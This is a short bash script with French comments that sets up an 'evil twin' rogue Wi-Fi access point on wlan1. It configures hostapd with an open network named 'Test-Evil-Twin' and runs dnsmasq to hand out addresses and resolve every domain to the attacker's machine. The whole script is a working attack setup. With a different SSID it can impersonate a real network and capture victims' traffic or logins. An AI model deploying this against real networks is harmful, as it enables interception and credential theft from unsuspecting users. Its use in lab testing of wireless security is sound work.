#!/bin/bash

echo "=== Test Evil Twin sur wlan1 ==="

# Arrêter les processus existants sur wlan1
echo "Arrêt des processus existants..."
sudo pkill -f "hostapd.*wlan1" 2>/dev/null
sudo pkill -f "dnsmasq.*wlan1" 2>/dev/null
sleep 1

# Configurer wlan1
echo "Configuration de wlan1..."
sudo ip link set wlan1 down
sudo ip addr flush dev wlan1
sudo ip link set wlan1 up
sudo iw dev wlan1 set type __ap
sudo ip addr add 192.168.100.1/24 dev wlan1

# Créer config hostapd
echo "Création config hostapd..."
cat > /tmp/evil_test.conf <<EOF
interface=wlan1
driver=nl80211
ssid=Test-Evil-Twin
hw_mode=g
channel=11
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF

# Créer config dnsmasq
echo "Création config dnsmasq..."
cat > /tmp/dnsmasq_evil.conf <<EOF
interface=wlan1
bind-interfaces
listen-address=192.168.100.1
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
EOF

# Démarrer les services
echo "Démarrage dnsmasq..."
sudo dnsmasq -C /tmp/dnsmasq_evil.conf -x /tmp/dnsmasq_evil.pid

echo "Démarrage hostapd..."
sudo hostapd /tmp/evil_test.conf -B -P /tmp/hostapd_evil.pid

echo "=== Evil Twin 'Test-Evil-Twin' démarré sur wlan1 (canal 11) ==="
echo "IP: 192.168.100.1"
echo "DHCP: 192.168.100.10-250"